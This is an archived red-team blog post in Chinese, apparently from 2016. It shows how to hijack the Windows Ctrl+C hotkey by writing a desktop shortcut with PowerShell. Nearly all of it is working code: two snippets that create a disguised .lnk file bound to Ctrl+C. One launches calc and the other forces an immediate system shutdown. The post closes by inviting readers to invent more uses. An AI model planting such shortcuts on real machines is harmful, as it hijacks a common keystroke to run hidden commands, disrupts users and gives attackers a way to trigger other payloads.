---
title: Hijacking Common Windows Shortcuts with Powershell
author: Ridter
blog_name: Evi1cg's blog
blog_url: https://evi1cg.me/
source_url: https://evi1cg.me/archives/hijacking-common-windows-shortcuts-with-powershell.html
published_at: '2016-06-13'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags:
- Red Team
- Hack
- 半吊子程序猿
- web
summary: 'Demo: 劫持快捷键，执行命令。 Code: calc: $WshShell = New-Object -comObject WScript.Shell $Shortcut = $WshShell.CreateShortcut("desktop\desktoppayload.lnk")
  $Shortcut.Targe...'
license: 版权归原作者所有
content_hash: sha256:e320f453bfa81a5cb9ff9a13d03b2bf6a1cedc5704ad8c955046b76676f38031
---

> **原文标题**：Hijacking Common Windows Shortcuts with Powershell
> **作者 / 博客**：Ridter（[Evi1cg's blog](https://evi1cg.me/)）
> **原文链接**：<https://evi1cg.me/archives/hijacking-common-windows-shortcuts-with-powershell.html>
> **发布日期**：2016-06-13 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

Demo:

![demo.gif](./images/01.gif)

劫持快捷键，执行命令。

**Code:**

calc:

```
$WshShell = New-Object -comObject WScript.Shell
$Shortcut = $WshShell.CreateShortcut("desktop\desktoppayload.lnk")
$Shortcut.TargetPath = "%SystemRoot%\system32\WindowsPowerShell\v1.0\powershell.exe"
$Shortcut.IconLocation = "%SystemRoot%\System32\Shell32.dll,21"
$Shortcut.hotkey = "ctrl+c"
$Shortcut.Arguments = 'calc'
$Shortcut.Save()
```

shutdown:

```
$WshShell = New-Object -comObject WScript.Shell
$Shortcut = $WshShell.CreateShortcut("desktop\desktoppayload.lnk")
$Shortcut.TargetPath = "%SystemRoot%\system32\WindowsPowerShell\v1.0\powershell.exe"
$Shortcut.IconLocation = "%SystemRoot%\System32\Shell32.dll,21"
$Shortcut.hotkey = "ctrl+c"
$Shortcut.Arguments = 'shutdown /s /t 0'
$Shortcut.Save()
```

更多玩儿法，你来创造~
